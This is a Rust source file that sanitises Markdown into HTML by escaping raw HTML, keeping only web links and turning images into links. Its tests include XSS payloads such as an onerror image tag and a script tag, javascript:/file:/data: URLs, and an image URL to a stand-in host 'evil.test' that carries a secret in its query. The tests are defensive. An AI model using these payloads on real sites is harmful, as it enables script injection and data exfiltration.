//! Markdown to HTML that is safe to put in the window: raw HTML is shown as
//! text, only web links survive, and images become links so that a reply can
//! never make the app load something from the internet by itself.

use pulldown_cmark::{html, CowStr, Event, LinkType, Options, Parser, Tag, TagEnd};

pub fn is_web_link(url: &str) -> bool {
    let u = url.trim().to_ascii_lowercase();
    u.starts_with("https://") || u.starts_with("http://")
}

pub fn markdown(src: &str) -> String {
    let opts = Options::ENABLE_TABLES | Options::ENABLE_STRIKETHROUGH | Options::ENABLE_TASKLISTS;
    let link = |url: CowStr<'_>, title| Tag::Link {
        link_type: LinkType::Inline,
        dest_url: if is_web_link(&url) { url.into_string().into() } else { "#".into() },
        title,
        id: "".into(),
    };
    let events = Parser::new_ext(src, opts).map(|e| match e {
        Event::Html(t) | Event::InlineHtml(t) => Event::Text(t),
        Event::SoftBreak => Event::HardBreak,
        Event::Start(Tag::Link { dest_url, title, .. })
        | Event::Start(Tag::Image { dest_url, title, .. }) => Event::Start(link(dest_url, title)),
        Event::End(TagEnd::Image) => Event::End(TagEnd::Link),
        other => other,
    });
    let mut out = String::with_capacity(src.len() * 3 / 2);
    html::push_html(&mut out, events);
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn raw_html_is_only_text() {
        let h = markdown("hi <img src=x onerror=alert(1)>\n\n<script>alert(1)</script>");
        assert!(!h.contains("<img") && !h.contains("<script"), "{h}");
        assert!(h.contains("&lt;script&gt;"), "{h}");
    }

    #[test]
    fn only_web_links_survive() {
        assert!(markdown("[a](https://x.com/y)").contains("href=\"https://x.com/y\""));
        for bad in ["javascript:alert(1)", "file:///c:/x", "data:text/html,x"] {
            let h = markdown(&format!("[a]({bad})"));
            assert!(h.contains("href=\"#\""), "{h}");
        }
    }

    #[test]
    fn images_become_links() {
        let h = markdown("![pic](https://evil.test/p?d=secret)");
        assert!(!h.contains("<img") && h.contains("<a "), "{h}");
    }
}
